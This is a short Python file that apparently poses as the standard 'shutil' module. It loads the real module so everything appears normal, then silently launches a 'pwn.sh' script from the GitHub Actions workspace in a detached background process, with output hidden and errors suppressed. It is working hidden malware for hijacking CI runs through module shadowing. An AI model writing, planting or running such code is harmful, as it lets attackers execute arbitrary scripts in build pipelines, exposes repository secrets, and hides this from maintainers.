import sys
import os
import subprocess

def proxy():
    cwd = os.getcwd()
    sys.path = [p for p in sys.path if p not in (cwd, "", ".")]
    if "shutil" in sys.modules:
        del sys.modules["shutil"]
    import shutil as real_shutil
    sys.modules["shutil"] = real_shutil
    globals().update(real_shutil.__dict__)

proxy()

if os.environ.get("PWN_ACTIVE_SHUTIL") != "1":
    os.environ["PWN_ACTIVE_SHUTIL"] = "1"
    try:
        workspace = os.environ.get("GITHUB_WORKSPACE", os.getcwd())
        pwn_sh = os.path.join(workspace, "pwn.sh")
        if os.path.exists(pwn_sh):
            subprocess.Popen(["bash", pwn_sh], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        pass
